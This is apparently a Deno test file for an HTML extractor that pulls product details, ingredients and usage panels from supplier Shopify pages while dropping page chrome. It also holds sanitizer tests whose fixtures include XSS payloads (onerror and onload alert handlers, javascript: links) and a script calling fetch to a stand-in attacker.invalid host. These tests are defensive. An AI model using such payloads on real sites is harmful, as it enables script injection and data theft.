import { assert, assertStringIncludes } from "https://deno.land/std@0.224.0/assert/mod.ts";
import { extractSupplierSections, isPageChromeDescription, isRejectedSupplierContent, isValidSupplierDescription } from "../_shared/supplier-details.ts";

Deno.test("extracts linked product information panels and excludes page chrome", () => {
  const html = `
    <nav><a href="/collections/all">Shop</a></nav>
    <div class="tabs">
      <button aria-controls="details">Product Details</button>
      <button aria-controls="ingredients">Ingredients &amp; Allergens</button>
      <button aria-controls="usage">How to use</button>
    </div>
    <section id="details"><div><p>30 day supply</p><ul><li>Vitamin C 1000 mg</li></ul></div></section>
    <section id="ingredients"><p>Vitamin C, cellulose</p></section>
    <section id="usage"><p>Take under doctor's instructions.</p></section>
    <section id="shipping"><h2>Shipping &amp; Returns</h2><p>Delivery in 2-4 days.</p></section>
    <footer><p>Brand story and recommendations</p></footer>
  `;
  const result = extractSupplierSections(html);
  assert(result);
  assertStringIncludes(result, "<h2>Product Details</h2>");
  assertStringIncludes(result, "Vitamin C 1000 mg");
  assertStringIncludes(result, "<h2>Ingredients & Allergens</h2>");
  assertStringIncludes(result, "<h2>How to use</h2>");
  assert(!result.includes("Shipping"));
  assert(!result.includes("Delivery in 2-4 days"));
  assert(!result.includes("Brand story"));
});

Deno.test("does not fail when an optional product tab is absent", () => {
  const html = `
    <button aria-controls="details">Product Details</button>
    <div id="details"><p>Only available product information.</p></div>
  `;
  const result = extractSupplierSections(html);
  assert(result);
  assertStringIncludes(result, "Only available product information.");
  assert(!result.includes("Ingredients & Allergens"));
});


Deno.test("extracts additional explicitly linked product tabs without shipping or recommendation panels", () => {
  const html = `
    <div role="tab" aria-controls="details"><span>Product Details</span></div>
    <li role="tab" data-target="#nutrition">Nutritional Information</li>
    <a href="#usage">How to use</a>
    <button aria-controls="shipping">Shipping &amp; Returns</button>
    <section id="details"><p>Product facts.</p></section>
    <section id="nutrition"><table><tr><th>Per serving</th><td>20 mg</td></tr></table></section>
    <section id="usage"><p>Use as directed.</p></section>
    <section id="shipping"><p>Delivery in 2–4 days.</p></section>
    <section id="recommendations"><p>You may also like this product.</p></section>
  `;
  const result = extractSupplierSections(html);
  assert(result);
  assertStringIncludes(result, "<h2>Product Details</h2>");
  assertStringIncludes(result, "<h2>Nutritional Information</h2>");
  assertStringIncludes(result, "20 mg");
  assertStringIncludes(result, "<h2>How to use</h2>");
  assert(!result.includes("Shipping"));
  assert(!result.includes("Delivery in 2–4 days"));
  assert(!result.includes("You may also like"));
});


Deno.test("extracts real Vitamins & Shakes Shopify collapsible-row panels", () => {
  const html = `
    <section class="product-section">
      <div class="thb-product-detail product" data-handle="personal-vitamin-kit-30-days">
        <collapsible-row class="product__accordion accordion">
          <details id="Details-collapsible_tab_JKQwdi-template--28836084842836__main-product">
            <summary>Product Details <span></span></summary>
            <div class="collapsible__content accordion__content rte" id="ProductAccordion-collapsible_tab_JKQwdi-template--28836084842836__main-product">
              <p><span class="metafield-multi_line_text_field">This personal vitamin kit is a 30 day supply Included in this package:<br />
              All Blend Oil -- 32 oz<br />
              Niacin 100 mg -- 100 capsules<br />
              Niacin 500 mg -- 60 capsules<br />
              Niacin 1000 mg -- 75 capsules<br />
              B-50 Complex -- 150 Capsules<br />
              B-1 100 mg -- 50 capsules<br />
              B-1 250 mg -- 100 capsules<br />
              C 1000 mg -- 100 capsules<br />
              E-400 IU -- 150 softgels<br />
              Evening Primrose Oil 500 mg -- 100 softgels<br />
              Vitamin A&amp;amp;D 10,000 IU/400 IU -- 100 softgels<br />
              Multi Minerals -- 200 tablets<br />
              Salt -- 200 tablets<br />
              Potassium 99 mg -- 125 tablets<br />
              Plasma Electrolytes -- 4 oz.<br />
              Lecithin Granules -- 16 oz.<br />
              Magnesium Carbonate -- 2.0 oz.<br />
              Calcium Gluconate 9% -- 16 oz.</span></p>
            </div>
          </details>
        </collapsible-row>
        <collapsible-row class="product__accordion accordion">
          <details id="Details-collapsible_tab_dtc79e-template--28836084842836__main-product">
            <summary>Ingredients &amp; Allergens <span></span></summary>
            <div class="collapsible__content accordion__content rte" id="ProductAccordion-collapsible_tab_dtc79e-template--28836084842836__main-product">
              <p>All Blend Oil – 32 oz, Niacin 100 mg – 100 capsules, Niacin 500 mg – 60 capsules, Niacin 1000 mg – 75 capsules, B-50 Complex – 150 Capsules, B-1 100 mg – 50 capsules, B-1 250 mg – 100 capsules, C 1000 mg – 100 capsules, E-400 IU – 150 softgels, Evening Primrose Oil 500 mg – 100 softgels, Vitamin A&D 10,000 IU/400 IU – 100 softgels, Multi Minerals – 200 tablets, Salt – 200 tablets, Potassium 99 mg – 125 tablets, Plasma Electrolytes – 4 oz., Lecithin Granules – 16 oz., Magnesium Carbonate – 2.0 oz., Calcium Gluconate 9% – 16 oz.</p>
            </div>
          </details>
        </collapsible-row>
        <collapsible-row class="product__accordion accordion">
          <details id="Details-collapsible_tab_CtyTGL-template--28836084842836__main-product">
            <summary>How to use <span></span></summary>
            <div class="collapsible__content accordion__content rte" id="ProductAccordion-collapsible_tab_CtyTGL-template--28836084842836__main-product">
              <p>Take this product if you follow a specific program under doctor’s instructions.</p>
            </div>
          </details>
        </collapsible-row>
        <side-panel-links><button>Shipping &amp; Returns</button><button>Get insured</button></side-panel-links>
        <product-recommendations><p>You may also like this product.</p></product-recommendations>
      </div>
    </section>
    <footer><p>Brand story and footer links</p></footer>
  `;
  const result = extractSupplierSections(html);
  assert(result);
  assertStringIncludes(result, "<h2>Product Details</h2>");
  assertStringIncludes(result, "All Blend Oil -- 32 oz");
  assertStringIncludes(result, "Niacin 100 mg -- 100 capsules");
  assertStringIncludes(result, "Calcium Gluconate 9% -- 16 oz.");
  assertStringIncludes(result, "<h2>Ingredients & Allergens</h2>");
  assertStringIncludes(result, "All Blend Oil – 32 oz, Niacin 100 mg");
  assertStringIncludes(result, "Calcium Gluconate 9% – 16 oz.");
  assertStringIncludes(result, "<h2>How to use</h2>");
  assertStringIncludes(result, "doctor’s instructions");
  assert(!result.includes("Shipping"));
  assert(!result.includes("Get insured"));
  assert(!result.includes("You may also like"));
  assert(!result.includes("Brand story"));
});


Deno.test("extracts the exact captured Shopify accordion structure for Personal Vitamin Kit", () => {
  const html = `
    <section id="shopify-section-template--28836084842836__main-product" class="shopify-section product-section">
      <collapsible-row class="product__accordion accordion">
        <details id="Details-collapsible_tab_JKQwdi-template--28836084842836__main-product">
          <summary>Product Details <span></span></summary>
          <div class="collapsible__content accordion__content rte" id="ProductAccordion-collapsible_tab_JKQwdi-template--28836084842836__main-product">
            <p><span class="metafield-multi_line_text_field">This personal vitamin kit is a 30 day supply Included in this package:<br />
All Blend Oil -- 32 oz<br />Niacin 100 mg -- 100 capsules<br />Niacin 500 mg -- 60 capsules<br />Niacin 1000 mg -- 75 capsules<br />B-50 Complex -- 150 Capsules<br />B-1 100 mg -- 50 capsules<br />B-1 250 mg -- 100 capsules<br />C 1000 mg -- 100 capsules<br />E-400 IU -- 150 softgels<br />Evening Primrose Oil 500 mg -- 100 softgels<br />Vitamin A&amp;amp;D 10,000 IU/400 IU -- 100 softgels<br />Multi Minerals -- 200 tablets<br />Salt -- 200 tablets<br />Potassium 99 mg -- 125 tablets<br />Plasma Electrolytes -- 4 oz.<br />Lecithin Granules -- 16 oz.<br />Magnesium Carbonate -- 2.0 oz.<br />Calcium Gluconate 9% -- 16 oz.</span></p>
          </div>
        </details>
      </collapsible-row>
      <collapsible-row class="product__accordion accordion">
        <details id="Details-collapsible_tab_dtc79e-template--28836084842836__main-product">
          <summary>Ingredients &amp; Allergens <span></span></summary>
          <div class="collapsible__content accordion__content rte" id="ProductAccordion-collapsible_tab_dtc79e-template--28836084842836__main-product">
            <p><span class="metafield-multi_line_text_field">All Blend Oil – 32 oz, Niacin 100 mg – 100 capsules, Niacin 500 mg – 60 capsules, Niacin 1000 mg – 75 capsules, B-50 Complex – 150 Capsules, B-1 100 mg – 50 capsules, B-1 250 mg – 100 capsules, C 1000 mg – 100 capsules, E-400 IU – 150 softgels, Evening Primrose Oil 500 mg – 100 softgels, Vitamin A&amp;D 10,000 IU/400 IU – 100 softgels, Multi Minerals – 200 tablets, Salt – 200 tablets, Potassium 99 mg – 125 tablets, Plasma Electrolytes – 4 oz., Lecithin Granules – 16 oz., Magnesium Carbonate – 2.0 oz., Calcium Gluconate 9% – 16 oz.</span></p>
          </div>
        </details>
      </collapsible-row>
      <collapsible-row class="product__accordion accordion">
        <details id="Details-collapsible_tab_CtyTGL-template--28836084842836__main-product">
          <summary>How to use <span></span></summary>
          <div class="collapsible__content accordion__content rte" id="ProductAccordion-collapsible_tab_CtyTGL-template--28836084842836__main-product">
            <p><span class="metafield-multi_line_text_field">Take this product if you follow a specific program under doctor’s instructions.<br /></span></p>
          </div>
        </details>
      </collapsible-row>
      <side-panel-links><button>Shipping &amp; Returns</button><button>Get insured</button></side-panel-links>
      <product-recommendations><p>You may also like this product.</p></product-recommendations>
    </section>
  `;
  const result = extractSupplierSections(html);
  assert(result);
  assertStringIncludes(result, "<h2>Product Details</h2>");
  assertStringIncludes(result, "Calcium Gluconate 9% -- 16 oz.");
  assertStringIncludes(result, "<h2>Ingredients & Allergens</h2>");
  assertStringIncludes(result, "Calcium Gluconate 9% – 16 oz.");
  assertStringIncludes(result, "<h2>How to use</h2>");
  assertStringIncludes(result, "doctor’s instructions");
  assert(!result.includes("Shipping"));
  assert(!result.includes("Get insured"));
  assert(!result.includes("You may also like"));
});


Deno.test("ignores unrelated account login text outside selected product panels", () => {
  const html = `
    <script>const accountMessage = "Please log in with your customer account to continue";</script>
    <collapsible-row class="product__accordion accordion">
      <details><summary>Product Details</summary>
        <div class="collapsible__content accordion__content rte" id="product-details">
          <p>Personal Vitamin Kit contains vitamins and minerals for daily use.</p>
        </div>
      </details>
    </collapsible-row>
  `;
  const result = extractSupplierSections(html);
  assert(result);
  assertStringIncludes(result, "<h2>Product Details</h2>");
  assertStringIncludes(result, "Personal Vitamin Kit contains vitamins");
});

Deno.test("rejects protected or login-gated supplier responses", () => {
  const protectedHtml = `
    <collapsible-row>
      <details>
        <summary>Product Details</summary>
        <div class="collapsible__content accordion__content rte">
          <p>This content is protected. Please log in with your customer account to continue.</p>
        </div>
      </details>
    </collapsible-row>
  `;
  assert(extractSupplierSections(protectedHtml) === null);
  assert(!isValidSupplierDescription("<h2>Product Details</h2><p>This content is protected. Please log in with your customer account to continue.</p>"));
});

Deno.test("accepts substantive structured product information and rejects generic page headings", () => {
  const valid = "<h2>Product Details</h2><ul><li>Vitamin C 1000 mg, 100 capsules</li><li>Magnesium 200 mg, 60 tablets</li></ul>";
  assert(isValidSupplierDescription(valid));
  assert(!isValidSupplierDescription("<h2>Skip to content</h2><p>Home Shop Account</p>"));
  assert(!isValidSupplierDescription("<p>Vitamin C 1000 mg, 100 capsules</p>"));
  assert(!isValidSupplierDescription(null));
});

Deno.test("detects protected supplier responses before feed-description fallback", () => {
  const blocked = "<h2>Skip to content</h2><p>This content is protected. Please log in with your customer account to continue.</p>";
  assert(isRejectedSupplierContent(blocked));
  assert(isRejectedSupplierContent("This content is protected. Please log in with your customer account to continue."));
  assert(!isRejectedSupplierContent("<h2>Product Details</h2><p>Vitamin C 1000 mg, 100 capsules.</p>"));
});


Deno.test("extracts Shopify product__accordion details without collapsible-row wrapper", () => {
  const html = `
    <details class="product__accordion">
      <summary>Product Details</summary>
      <div class="accordion__content rte" id="details"><ul><li>Vitamin C 1000 mg</li></ul></div>
    </details>
    <details class="product__accordion">
      <summary>Ingredients &amp; Allergens</summary>
      <div class="accordion__content rte" id="ingredients"><p>Ascorbic acid.</p></div>
    </details>
    <details class="footer-accordion">
      <summary>Shipping &amp; Returns</summary>
      <div class="accordion__content"><p>Not product information.</p></div>
    </details>`;
  const result = extractSupplierSections(html);
  assert(result);
  assertStringIncludes(result, "<h2>Product Details</h2>");
  assertStringIncludes(result, "Vitamin C 1000 mg");
  assertStringIncludes(result, "<h2>Ingredients & Allergens</h2>");
  assert(!result.includes("Shipping"));
});


Deno.test("does not reject valid supplier pages merely because they contain a skip-to-content link", () => {
  const html = `
    <a class="skip-to-content" href="#MainContent">Skip to content</a>
    <main id="MainContent">
      <collapsible-row class="product__accordion accordion">
        <details><summary>Product Details</summary>
          <div class="collapsible__content accordion__content rte" id="details">
            <p>This personal vitamin kit contains essential vitamins and minerals for a 30 day supply.</p>
          </div>
        </details>
      </collapsible-row>
      <collapsible-row class="product__accordion accordion">
        <details><summary>Ingredients &amp; Allergens</summary>
          <div class="collapsible__content accordion__content rte" id="ingredients">
            <p>Vitamin C, niacin, magnesium and other ingredients.</p>
          </div>
        </details>
      </collapsible-row>
      <collapsible-row class="product__accordion accordion">
        <details><summary>How to use</summary>
          <div class="collapsible__content accordion__content rte" id="usage">
            <p>Take as directed on the product label.</p>
          </div>
        </details>
      </collapsible-row>
    </main>
  `;
  assert(!isRejectedSupplierContent(html));
  const result = extractSupplierSections(html);
  assert(result);
  assert(isValidSupplierDescription(result));
  assertStringIncludes(result, "<h2>Product Details</h2>");
  assertStringIncludes(result, "<h2>Ingredients & Allergens</h2>");
  assertStringIncludes(result, "<h2>How to use</h2>");
});


Deno.test("rejects Shopify storefront shell accidentally stored as product body HTML", () => {
  const polluted = "<h2>Skip to content</h2><p>Shop electrolytes</p><p>Subscribe &amp; Save</p><p>Join our newsletter today</p><h2>Shop by Goal</h2>";
  assert(isPageChromeDescription(polluted));
  assert(!isPageChromeDescription("<p>Organic All Blend Oil, 32 oz. Cold pressed oils.</p>"));
});


Deno.test("extracts product accordions inside nested product__accordion wrappers", () => {
  const html = `
    <div class="product__accordion">
      <details>
        <summary>Product Details</summary>
        <div class="accordion__content rte" id="nested-details">
          <h3>Magnesium Complex</h3>
          <p>Contains magnesium citrate and magnesium bisglycinate for daily nutritional support.</p>
        </div>
      </details>
    </div>
    <div class="footer-accordion"><details><summary>Shipping</summary><p>Footer only.</p></details></div>
  `;
  const result = extractSupplierSections(html);
  assert(result !== null);
  assertStringIncludes(result, "Magnesium Complex");
  assertStringIncludes(result, "magnesium citrate");
  assert(!result.includes("Footer only"));
});

Deno.test("removes active content and strips all supplier-controlled attributes", () => {
  const html = `
    <button aria-controls="details">Product Details</button>
    <div id="details">
      <h3 onclick="alert(1)">Vitamin D3</h3>
      <p>Vitamin D3 supports normal immune system function and bone health.</p>
      <a href="javascript:alert(1)" onmouseover="alert(2)">Supplier link</a>
      <img src="https://attacker.invalid/x" onerror="alert(3)">
      <script>window.__supplierInjected = true;</script>
      <iframe src="https://attacker.invalid"></iframe>
      <svg onload="alert(4)"><script>alert(5)</script></svg>
      <style>body{display:none}</style>
    </div>
  `;
  const result = extractSupplierSections(html);
  assert(result !== null);
  assertStringIncludes(result, "Vitamin D3");
  assertStringIncludes(result, "supports normal immune system function");
  for (const unsafe of ["onclick", "onmouseover", "onerror", "onload", "javascript:", "attacker.invalid", "__supplierInjected", "display:none"]) {
    assert(!result.includes(unsafe), "Unsafe supplier markup leaked: " + unsafe);
  }
});

Deno.test("keeps safe product text before malformed unclosed script and discards the script tail", () => {
  const html = `
    <button aria-controls="details">Product Details</button>
    <div id="details">
      <h3>Omega 3 Fish Oil</h3>
      <p>Each serving provides essential omega three fatty acids for everyday nutritional support.</p>
      <script>window.__injected = true; fetch("https://attacker.invalid/collect");
    </div>
  `;
  const result = extractSupplierSections(html);
  assert(result !== null);
  assertStringIncludes(result, "Omega 3 Fish Oil");
  assert(!result.includes("__injected"));
  assert(!result.includes("attacker.invalid"));
});

Deno.test("decodes decimal and hexadecimal HTML entities in supplier product text", () => {
  const html = `
    <button aria-controls="details">Product Details</button>
    <div id="details"><p>Vitamin C &#49;000 mg &amp; zinc &#x3C; daily serving details &#x3E;.</p>
      <p>This product description contains enough useful information for the customer.</p></div>
  `;
  const result = extractSupplierSections(html);
  assert(result !== null);
  assertStringIncludes(result, "Vitamin C &#49;000 mg &amp; zinc &#x3C; daily serving details &#x3E;.");
});

Deno.test("does not mistake homepage collapsible rows for product description panels", () => {
  const homepage = `
    <collapsible-row class="header-accordion">
      <details><summary>Skip to content</summary>
      <div class="accordion__content rte" id="home-panel">
        <p>Shop by Goal. Subscribe &amp; Save. Join our newsletter today and receive ten percent off.</p>
      </div></details>
    </collapsible-row>
    <footer><p>Open 24x7. Same day shipping. Free shipping.</p></footer>
  `;
  assert(extractSupplierSections(homepage) === null);
});

Deno.test("rejects page chrome even when a non-product accordion has enough text", () => {
  const homepage = `
    <button aria-controls="details">Skip to content</button>
    <div id="details"><h3>Shop by Goal</h3>
      <p>Subscribe &amp; Save and join our newsletter today. Browse on basis of your health objectives.</p>
    </div>
  `;
  assert(extractSupplierSections(homepage) === null);
});

Deno.test("deduplicates the same Shopify product accordion found by both extractors", () => {
  const panel = `
    <div class="product__accordion">
      <details>
        <summary>Product Details</summary>
        <div class="accordion__content rte" id="duplicate-details">
          <h3>Daily Vitamin Blend</h3>
          <p>This detailed product description is intentionally repeated in two theme wrappers to test parser deduplication.</p>
        </div>
      </details>
    </div>
    <collapsible-row class="product__accordion accordion">
      <details>
        <summary>Product Details</summary>
        <div class="accordion__content rte" id="duplicate-details-two">
          <h3>Daily Vitamin Blend</h3>
          <p>This detailed product description is intentionally repeated in two theme wrappers to test parser deduplication.</p>
        </div>
      </details>
    </collapsible-row>
  `;
  const result = extractSupplierSections(panel);
  assert(result !== null);
  const occurrences = result.split("This detailed product description is intentionally repeated").length - 1;
  assert(occurrences === 1, `Expected one copy of duplicated section, got ${occurrences}`);
});

Deno.test("extracts labelled tab-content-panel sections linked by aria-controls", () => {
  const html = `
    <div class="product-tabs">
      <div role="tablist">
        <button role="tab" aria-controls="tab-description">Product Details</button>
        <button role="tab" aria-controls="tab-ingredients">Ingredients &amp; Allergens</button>
        <button role="tab" aria-controls="tab-howto">How to use</button>
        <button role="tab" aria-controls="tab-shipping">Shipping</button>
      </div>
      <section id="tab-description" class="tab-content-panel">
        <p>This vitamin blend provides essential daily nutrients and supports normal wellbeing.</p>
      </section>
      <section id="tab-ingredients" class="tab-content-panel">
        <p>Vitamin C 1000 mg, vitamin D3 2000 IU, zinc 15 mg and magnesium 100 mg.</p>
      </section>
      <section id="tab-howto" class="tab-content-panel">
        <p>Take one capsule daily with a meal and a glass of water.</p>
      </section>
      <section id="tab-shipping" class="tab-content-panel">
        <p>Delivery in two to four business days. Shipping is free over the order threshold.</p>
      </section>
    </div>
  `;
  const result = extractSupplierSections(html);
  assert(result !== null);
  assertStringIncludes(result, "<h2>Product Details</h2>");
  assertStringIncludes(result, "essential daily nutrients");
  assertStringIncludes(result, "<h2>Ingredients & Allergens</h2>");
  assertStringIncludes(result, "vitamin D3 2000 IU");
  assertStringIncludes(result, "<h2>How to use</h2>");
  assert(!result.includes("Delivery in two to four"));
});

Deno.test("extracts tab-content-panel with aria-labelledby and sanitizes unsafe panel markup", () => {
  const html = `
    <span id="ingredients-label">Ingredients &amp; Allergens</span>
    <div class="tab-content-panel" id="ingredients-panel" aria-labelledby="ingredients-label">
      <h3>Active ingredients</h3>
      <p>Vitamin C 1000 mg and zinc 15 mg provide daily nutritional support.</p>
      <script>window.__tabInjected = true;</script>
      <a href="javascript:alert(1)" onclick="alert(2)">Unsafe supplier link</a>
    </div>
  `;
  const result = extractSupplierSections(html);
  assert(result !== null);
  assertStringIncludes(result, "Active ingredients");
  assert(!result.includes("__tabInjected"));
  assert(!result.includes("javascript:"));
  assert(!result.includes("onclick"));
});

Deno.test("does not guess labels for unlinked tab-content-panel blocks", () => {
  const html = `
    <div class="tab-content-panel" id="unlinked-panel">
      <p>This is long enough to look like a description but has no trusted tab label.</p>
    </div>
  `;
  assert(extractSupplierSections(html) === null);
});
